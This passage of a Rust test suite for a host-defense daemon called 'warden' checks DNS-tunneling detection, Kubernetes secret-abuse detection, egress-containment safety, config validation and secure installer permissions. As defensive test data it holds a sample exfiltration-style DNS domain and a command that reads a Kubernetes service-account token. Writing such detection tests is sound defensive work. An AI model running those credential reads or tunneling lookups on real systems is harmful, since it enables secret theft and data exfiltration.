    let mut dpi = warden::dpi_meta::DpiIntelligenceEngine::new();
    dpi.record_domain_ip_binding_anchored(
        42,
        Some(1000),
        "old-proc.example",
        "203.0.113.10",
        10_000,
    );
    // Different starttime on recycled PID 42 must NOT inherit old-proc.example
    assert!(dpi
        .correlate_connection_anchored(42, Some(2000), "203.0.113.10", 11_000)
        .is_none());
    // Same starttime matches
    assert_eq!(
        dpi.correlate_connection_anchored(42, Some(1000), "203.0.113.10", 11_000)
            .and_then(|c| c.domain)
            .as_deref(),
        Some("old-proc.example")
    );
    // on_proc_exit clears the binding
    dpi.on_proc_exit(42, Some(1000));
    assert!(dpi
        .correlate_connection_anchored(42, Some(1000), "203.0.113.10", 11_000)
        .is_none());
}

#[test]
fn w8_l17_unwired_cert_metadata_inspection_documented_in_known_limitations() {
    let doc = std::fs::read_to_string("docs/release/WARDEN_FINAL_KNOWN_LIMITATIONS.md")
        .expect("docs/release/WARDEN_FINAL_KNOWN_LIMITATIONS.md must exist");
    assert!(doc.contains("inspect_cert_metadata"));
    assert!(doc.contains("Unwired"));
}

#[test]
fn w8_l18_check_ip_safety_blocks_rfc6598_cgnat_range() {
    let prop =
        warden::net_defense::propose_egress_containment("100.64.1.10", Some(443), "test", 600);
    assert!(
        !prop.safe_to_arm,
        "W8-L18: 100.64.0.0/10 CGNAT must not be safe_to_arm"
    );
    assert!(prop.safety_guard_note.unwrap_or("").contains("RFC6598"));
}

#[test]
fn w8_l19_dns_non_leftmost_label_entropy_and_run_k8s_sa_path_covered() {
    // Non-leftmost high-entropy tunneling label behind short prefix "a."
    let dom = "a.q9x7k2m4p8v1z5n3b6c0d8f2g4h7j9l1r3t5w8y0a2e4.evil.example";
    let sig = warden::dpi_meta::analyze_dns_domain(dom)
        .expect("W8-L19: non-leftmost high-entropy DNS label must be detected");
    assert_eq!(sig.kind, "dns_tunneling_exfiltration");

    // /run/secrets/kubernetes.io/serviceaccount in cmdline
    let proc = warden::detect::ProcessInfo {
        pid: 500,
        ppid: 1,
        uid: 1000,
        comm: "cat".into(),
        exe: Some("/bin/cat".into()),
        cmdline: Some("cat /run/secrets/kubernetes.io/serviceaccount/token".into()),
        cgroup: None,
        starttime: Some(1),
    };
    let k8s_sig = warden::cloud_ai_defense::analyze_cloud_ai_threat(&proc, &[])
        .expect("W8-L19: /run/secrets/kubernetes.io/serviceaccount must trigger");
    assert_eq!(k8s_sig.id, "k8s_serviceaccount_or_secret_abuse");
}

#[test]
fn w8_l20_k8s_env_metadata_marked_untrusted_and_preserved_across_upsert() {
    let cg = "/kubepods.slice/kubepods-burstable.slice/kubepods-burstable-pod12345678_1234_1234_1234_1234567890ab.slice/cri-containerd-0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef.scope";
    let mut ctx = warden::fleet_context::parse_container_context(cg).expect("parsed k8s cgroup");
    assert_eq!(ctx.k8s_metadata_source, Some("cgroup"));
    warden::fleet_context::enrich_k8s_workload_from_env_bytes(
        &mut ctx,
        b"POD_NAMESPACE=prod\0POD_NAME=api-0\0CONTAINER_NAME=web\0",
    );
    assert_eq!(ctx.k8s_container_name.as_deref(), Some("web"));
    assert_eq!(
        ctx.k8s_metadata_source,
        Some("cgroup_and_proc_environ_untrusted")
    );

    let det_src = source_scan::module_source("src/detect.rs");
    assert!(det_src.contains("\"k8s_container_name\""));
    assert!(det_src.contains("\"k8s_metadata_source\""));
}

#[test]
fn w8_l21_heartbeat_rejects_pipe_and_http_loops_tighten_rcvtimeo() {
    let hb_src = std::fs::read_to_string("src/heartbeat.rs").unwrap();
    assert!(
        hb_src.contains("b'|'"),
        "W8-L21: heartbeat host must reject pipe delimiter"
    );
    assert!(hb_src.contains("timeout_sock.set_read_timeout(Some(remaining))"));

    let bridge_src = std::fs::read_to_string("src/bridge.rs").unwrap();
    assert!(bridge_src.contains(".filter(|c| !c.is_control())"));

    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    assert!(cs_src.contains("sock.set_read_timeout(Some(rem))"));
}

#[test]
fn w8_l22_active_authority_key_returns_none_when_node_revoked() {
    let mut fi: warden::stage3_hardening::FleetIdentityState =
        serde_json::from_value(serde_json::json!({
            "node_id": "node-1",
            "tenant_id": "t1",
            "enrolled_at_unix": 1000,
            "active_key_id": "k1",
            "active_pub_hex": "aa".repeat(32),
        }))
        .unwrap();
    assert!(fi.active_authority_key().is_some());
    fi.node_revoked = true;
    assert!(
        fi.active_authority_key().is_none(),
        "W8-L22: revoked node must return None"
    );
}

#[test]
fn w8_l23_cloud_sync_poller_breaks_cleanly_on_disconnected_ack_channel() {
    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    assert!(cs_src.contains("Err(mpsc::RecvTimeoutError::Disconnected) => {"));
    assert!(cs_src.contains("running.store(false, Ordering::Relaxed);"));
}

#[test]
fn w8_l24_finding_log_throttle_is_capped_at_8192_and_shrinks_on_prune() {
    let main_src = std::fs::read_to_string("src/daemon.rs").unwrap();
    assert!(main_src.contains("const LOG_THROTTLE_MAX_ENTRIES: usize = 8192;"));
    assert!(main_src.contains("self.seen.shrink_to(LOG_THROTTLE_PRUNE_AT);"));
}

#[test]
fn w8_l25_config_validate_rejects_invalid_c2_rules() {
    let mut cfg = warden::config::Config::safe_default();
    cfg.c2_rules.max_jitter = f64::NAN;
    assert!(
        cfg.validate().is_err(),
        "W8-L25: NaN max_jitter must fail validation"
    );

    let mut cfg2 = warden::config::Config::safe_default();
    cfg2.c2_rules.min_interval_secs = 600;
    cfg2.c2_rules.max_interval_secs = 10;
    assert!(
        cfg2.validate().is_err(),
        "W8-L25: min_interval > max_interval must fail validation"
    );

    let mut cfg3 = warden::config::Config::safe_default();
    cfg3.c2_rules.max_actors = 0;
    assert!(
        cfg3.validate().is_err(),
        "W8-L25: max_actors == 0 must fail validation"
    );
}

#[test]
fn w8_l26_doctor_computes_host_wide_egress_ready_from_btf_cap_net_admin_and_profile() {
    let doc_src = std::fs::read_to_string("src/doctor.rs").unwrap();
    assert!(doc_src.contains("&& matches!(btf, State::Present)"));
    assert!(doc_src.contains("&& holds_net_admin_early == Some(true)"));
    assert!(doc_src.contains("&& build_profile != \"core\""));
}

#[test]
fn w8_l27_audit_chain_logs_load_errors_and_uses_secure_fs_atomic_write() {
    let ac_src = std::fs::read_to_string("src/audit_chain.rs").unwrap();
    assert!(
        ac_src.contains("crate::secure_fs::atomic_write(")
            || ac_src.contains("crate::secure_fs::atomic_write_nosync(")
    );
    assert!(ac_src.contains("audit_chain: state file {} is not a regular file"));
}

#[test]
fn w8_l28_secure_fs_uses_component_mkdirat_openat_and_cloud_sync_migrated() {
    let sfs_src = std::fs::read_to_string("src/secure_fs.rs").unwrap();
    assert!(sfs_src.contains("libc::mkdirat("));
    assert!(sfs_src.contains("verify_intermediate_ancestor("));

    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    let non_test_cs = cs_src.split("#[cfg(test)]").next().unwrap_or(&cs_src);
    assert!(
        !non_test_cs.contains("std::fs::create_dir_all("),
        "W8-L28: production cloud_sync paths must use secure_fs::ensure_secure_parent_dir"
    );
}

#[test]
fn w8_l29_installer_makefile_and_sysusers_provision_warden_account_and_perms() {
    let sysusers = std::fs::read_to_string("systemd/warden.sysusers")
        .expect("systemd/warden.sysusers must exist");
    assert!(sysusers.contains("u warden -"));

    let wizard = std::fs::read_to_string("scripts/install_wizard.sh").unwrap();
    assert!(wizard.contains("groupadd --system warden"));
    assert!(wizard.contains("useradd --system --gid warden"));
    assert!(wizard.contains("CONF_MODE=\"0640\""));

    let mk = std::fs::read_to_string("Makefile").unwrap();
    assert!(mk.contains("install -d -m 0750 -o root -g warden $(CONFDIR)"));
    assert!(mk.contains("install -m 0640 -o root -g warden config/warden.toml"));
}

#[test]
fn w8_l30_export_clean_release_validates_version_against_traversal() {
    let sh = std::fs::read_to_string("scripts/export_clean_release.sh").unwrap();
    assert!(sh.contains("^[A-Za-z0-9._-]+$"));
    assert!(sh.contains("*\"..\"*"));
}

#[test]
fn w8_l31_deadman_unit_inserts_option_terminator_before_instance_arg() {
    let unit = std::fs::read_to_string("systemd/warden-deadman@.service").unwrap();
    assert!(unit.contains("ExecStart=/usr/bin/logger -p daemon.crit -t warden-deadman --"));
}

#[test]
fn w8_l32_evidence_manifest_derives_digest_dynamically_and_covers_deploy_files() {
    let py = std::fs::read_to_string("scripts/generate_evidence_manifest.py").unwrap();
    assert!(
        !py.contains("d2dde3fd"),
        "W8-L32: hardcoded stale digest must be removed"
    );
    assert!(py.contains("\"systemd/warden-deadman@.service\""));
    assert!(py.contains("\"config/warden.toml\""));
    assert!(py.contains("\"scripts/install_wizard.sh\""));
    assert!(py.contains("--expected-sha256"));
}
